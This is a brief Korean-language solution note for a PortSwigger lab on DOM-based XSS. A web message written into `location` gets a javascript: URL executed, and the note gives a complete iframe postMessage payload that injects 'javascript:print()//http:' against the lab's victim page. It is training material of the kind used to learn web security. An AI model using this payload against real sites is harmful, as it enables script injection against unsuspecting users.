# 웹 메시지와 JavaScript URL을 이용한 DOM XSS

- 원문: [Lab](https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-xss-using-web-messages-and-a-javascript-url)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

web message가 `location`에 쓰여 javascript: URL 실행.

## 풀이

```
<iframe src="https://VICTIM/" onload="this.contentWindow.postMessage('javascript:print()//http:','*')"></iframe>
```

## 포인트

- 메시지가 location sink로 흐를 때 스킴 주입.
